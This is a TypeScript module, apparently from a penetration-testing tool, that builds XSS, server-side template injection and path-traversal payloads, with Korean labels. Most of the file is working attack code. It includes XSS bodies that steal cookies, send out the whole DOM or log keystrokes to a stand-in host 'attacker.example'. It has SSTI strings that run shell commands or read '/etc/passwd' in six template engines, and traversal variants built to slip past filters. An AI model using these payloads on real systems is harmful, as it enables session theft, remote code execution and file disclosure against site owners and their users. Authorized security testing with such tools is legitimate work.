// Pentest payload builders. Pure functions — no network, no side effects.
// All payloads are documented examples for authorized security testing only.
// NOTE: SSTI advanced payloads (RCE/fileRead) are highly engine-version and
// configuration dependent. The "기본" labels are most reliable; alternates may
// require subclass index discovery or sandbox-bypass adjustments.

// ─────────────────────────────────────────────────────────────────
// XSS
// ─────────────────────────────────────────────────────────────────
export type XssContext = "html" | "attr" | "js" | "url" | "svg";
export type XssGoal = "alert" | "exfilCookie" | "exfilDom" | "redirect" | "keylogger";
export type XssEncoding = "none" | "html-entity" | "url" | "double-url" | "unicode";

export interface XssOptions {
  context: XssContext;
  goal: XssGoal;
  encoding: XssEncoding;
  collectorUrl?: string;
  redirectUrl?: string;
}

export interface XssVariant {
  label: string;
  payload: string;
  /** True if payload performs more than just a benign alert */
  risky: boolean;
  note?: string;
}

function jsBody(goal: XssGoal, opts: XssOptions): { code: string; risky: boolean; note?: string } {
  const collector = opts.collectorUrl?.trim() || "https://attacker.example/log";
  const redirect = opts.redirectUrl?.trim() || "https://attacker.example/phish";
  switch (goal) {
    case "alert":
      return { code: "alert(document.domain)", risky: false };
    case "exfilCookie":
      return {
        code: `new Image().src='${collector}?c='+encodeURIComponent(document.cookie)`,
        risky: true,
        note: "쿠키 탈취. HttpOnly 미설정 사이트에서만 동작.",
      };
    case "exfilDom":
      return {
        code: `fetch('${collector}',{method:'POST',body:document.documentElement.outerHTML})`,
        risky: true,
        note: "DOM 전체 외부 전송.",
      };
    case "redirect":
      return {
        code: `location='${redirect}'`,
        risky: true,
        note: "피싱/클릭재킹용 리다이렉트.",
      };
    case "keylogger":
      return {
        code: `document.addEventListener('keydown',e=>navigator.sendBeacon('${collector}',e.key))`,
        risky: true,
        note: "키스트로크 수집.",
      };
  }
}

function applyEncoding(s: string, enc: XssEncoding): string {
  switch (enc) {
    case "none":
      return s;
    case "html-entity":
      return s.replace(/[&<>"'`]/g, (c) => `&#${c.charCodeAt(0)};`);
    case "url":
      return encodeURIComponent(s);
    case "double-url":
      return encodeURIComponent(encodeURIComponent(s));
    case "unicode":
      return Array.from(s)
        .map((ch) => "\\u" + ch.charCodeAt(0).toString(16).padStart(4, "0"))
        .join("");
  }
}

export function buildXss(opts: XssOptions): XssVariant[] {
  const body = jsBody(opts.goal, opts);
  const out: XssVariant[] = [];
  const wrap = (label: string, raw: string, note?: string) => {
    const payload = applyEncoding(raw, opts.encoding);
    out.push({ label, payload, risky: body.risky, note: note ?? body.note });
  };

  switch (opts.context) {
    case "html":
      wrap("기본 <script>", `<script>${body.code}</script>`);
      wrap("이미지 onerror", `<img src=x onerror="${body.code}">`);
      wrap("svg onload", `<svg onload="${body.code}">`);
      wrap("iframe srcdoc", `<iframe srcdoc="<script>${body.code}</script>"></iframe>`);
      wrap(
        "details ontoggle (CSP-bypass-friendly)",
        `<details open ontoggle="${body.code}">x</details>`,
      );
      break;
    case "attr":
      wrap('속성 break-out (")', `"><script>${body.code}</script>`);
      wrap("이벤트 핸들러 주입", `" onmouseover="${body.code}" x="`);
      wrap("autofocus onfocus", `" autofocus onfocus="${body.code}" x="`);
      break;
    case "js":
      wrap("문자열 break-out", `';${body.code};//`);
      wrap("템플릿 리터럴 (백틱)", `\`;${body.code};//`);
      wrap("주석 우회", `*/${body.code}//`);
      break;
    case "url":
      wrap("javascript: 스킴", `javascript:${body.code}`);
      wrap("data: 스킴 HTML", `data:text/html,<script>${body.code}</script>`);
      break;
    case "svg":
      wrap("SVG 단독", `<svg/onload=${body.code}>`);
      wrap("SVG + animate", `<svg><animate onbegin=${body.code} attributeName=x dur=1s>`);
      break;
  }
  return out;
}

// ─────────────────────────────────────────────────────────────────
// SSTI
// ─────────────────────────────────────────────────────────────────
export type SstiEngine = "jinja2" | "twig" | "freemarker" | "erb" | "velocity" | "thymeleaf";
export type SstiStage = "detect" | "info" | "rce" | "fileRead";

export interface SstiPayload {
  engine: SstiEngine;
  label: string;
  payload: string;
  risky: boolean;
  note?: string;
}

export function buildSsti(engine: SstiEngine, stage: SstiStage, cmd?: string, file?: string): SstiPayload[] {
  const c = cmd?.trim() || "id";
  const f = file?.trim() || "/etc/passwd";
  const out: SstiPayload[] = [];
  const push = (label: string, payload: string, risky: boolean, note?: string) =>
    out.push({ engine, label, payload, risky, note });

  if (stage === "detect") {
    if (engine === "jinja2" || engine === "twig" || engine === "freemarker" || engine === "velocity")
      push("산술 평가", "{{7*7}}", false, "결과가 49면 SSTI 가능성.");
    if (engine === "erb") push("ERB 평가", "<%= 7*7 %>", false);
    if (engine === "thymeleaf") push("Thymeleaf 평가", "[[${7*7}]]", false);
    return out;
  }

  if (stage === "info") {
    if (engine === "jinja2") {
      push("config 노출", "{{config}}", false);
      push("self 노출", "{{self}}", false);
      push("MRO 탐색", "{{''.__class__.__mro__}}", false);
    }
    if (engine === "twig") push("_self 환경", "{{ _self.env }}", false);
    if (engine === "freemarker") push("Object class", '${"foo"?eval}', false);
    if (engine === "erb") push("ENV 덤프", "<%= ENV.to_h.to_s %>", false);
    return out;
  }

  if (stage === "rce") {
    if (engine === "jinja2") {
      push(
        "Jinja2 Python RCE",
        `{{''.__class__.__mro__[1].__subclasses__()|filter('namespace_eq','os._wrap_close')|first|attr('__init__')|attr('__globals__')|attr('__getitem__')('popen')('${c}')|attr('read')()}}`,
        true,
        "subclass 인덱스는 환경마다 다름. 보통 popen-기반 클래스 탐색 필요.",
      );
      push(
        "Jinja2 간단형 (lipsum)",
        `{{lipsum.__globals__['os'].popen('${c}').read()}}`,
        true,
      );
    }
    if (engine === "twig") {
      push(
        "Twig filter RCE",
        `{{['${c}']|filter('system')}}`,
        true,
      );
      push(
        "Twig _self.env (Symfony)",
        `{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("${c}")}}`,
        true,
      );
    }
    if (engine === "freemarker") {
      push(
        "Freemarker exec",
        `<#assign x="freemarker.template.utility.Execute"?new()>\${x("${c}")}`,
        true,
      );
    }
    if (engine === "erb") push("ERB shell", `<%= \`${c}\` %>`, true);
    if (engine === "velocity") {
      push(
        "Velocity Runtime exec",
        `#set($r=$class.inspect("java.lang.Runtime").type.getRuntime().exec("${c}"))$r`,
        true,
      );
    }
    if (engine === "thymeleaf") {
      push(
        "Thymeleaf Runtime exec",
        `__\${T(java.lang.Runtime).getRuntime().exec("${c}")}__::.x`,
        true,
      );
    }
    return out;
  }

  if (stage === "fileRead") {
    if (engine === "jinja2") {
      push(
        "Jinja2 file read",
        `{{get_flashed_messages.__globals__['__builtins__']['open']('${f}').read()}}`,
        true,
      );
    }
    if (engine === "twig") push("Twig file read (필터 체인 필요)", `{{include('${f}')}}`, true);
    if (engine === "erb") push("ERB File.read", `<%= File.read('${f}') %>`, true);
    if (engine === "freemarker") {
      push(
        "Freemarker file read",
        `<#assign f="freemarker.template.utility.Execute"?new()>\${f("cat ${f}")}`,
        true,
      );
    }
    return out;
  }
  return out;
}

// ─────────────────────────────────────────────────────────────────
// Path Traversal
// ─────────────────────────────────────────────────────────────────
export type TravEncoding = "none" | "url" | "double-url" | "unicode" | "utf8-overlong" | "back-slash";
export type TravBypass = "none" | "null-byte" | "dot-truncate" | "absolute" | "wrapper";

export interface TravOptions {
  target: string;
  depth: number;
  encoding: TravEncoding;
  bypass: TravBypass;
  /** OS hint affects target normalization (e.g. windows uses \\) */
  os: "linux" | "windows";
}

export interface TravVariant {
  label: string;
  payload: string;
  note?: string;
}

function encodeTrav(s: string, enc: TravEncoding): string {
  switch (enc) {
    case "none":
      return s;
    case "url":
      return s.replace(/\.\.\//g, "%2e%2e%2f").replace(/\.\.\\/g, "%2e%2e%5c");
    case "double-url":
      return s.replace(/\.\.\//g, "%252e%252e%252f").replace(/\.\.\\/g, "%252e%252e%255c");
    case "unicode":
      return s.replace(/\.\.\//g, "..%c0%af").replace(/\.\.\\/g, "..%c1%9c");
    case "utf8-overlong":
      return s.replace(/\.\.\//g, "%c0%2e%c0%2e%c0%2f");
    case "back-slash":
      return s.replace(/\//g, "\\");
  }
}

export function buildTraversal(opts: TravOptions): TravVariant[] {
  const sep = opts.os === "windows" ? "\\" : "/";
  const dots = (`..${sep}`).repeat(Math.max(1, Math.min(opts.depth, 12)));
  const target = opts.target.trim() || (opts.os === "windows" ? "windows\\win.ini" : "etc/passwd");
  let raw = `${dots}${target}`;

  if (opts.bypass === "absolute") raw = opts.os === "windows" ? `C:\\${target}` : `/${target}`;
  if (opts.bypass === "null-byte") raw = `${raw}%00.png`;
  if (opts.bypass === "dot-truncate")
    raw = `${raw}${".".repeat(2048)}`;
  if (opts.bypass === "wrapper") raw = `php://filter/convert.base64-encode/resource=${target}`;

  const encoded = encodeTrav(raw, opts.encoding);
  const variants: TravVariant[] = [
    { label: "기본", payload: encoded },
  ];

  // helpful additional well-known variants
  variants.push({
    label: "혼합 인코딩 (..%2f)",
    payload: `${"../".repeat(opts.depth).replace(/\//g, "%2f")}${target}`,
    note: "WAF가 ../를 차단할 때.",
  });
  variants.push({
    label: "double-decoding 우회",
    payload: `${"%252e%252e%252f".repeat(opts.depth)}${target}`,
  });
  if (opts.os === "linux") {
    variants.push({
      label: "백슬래시 정규화 우회",
      payload: `${"..\\".repeat(opts.depth)}${target}`,
      note: "일부 정규화기는 \\를 /로 변환 후 차단을 통과시킴.",
    });
  } else {
    variants.push({
      label: "UNC 경로",
      payload: `\\\\127.0.0.1\\C$\\${target}`,
      note: "SMB 공유 통한 우회.",
    });
  }
  variants.push({
    label: "PHP wrapper (소스 추출)",
    payload: `php://filter/convert.base64-encode/resource=${target}`,
    note: "타겟이 PHP면 파일 내용을 base64로 추출 가능.",
  });

  return variants;
}
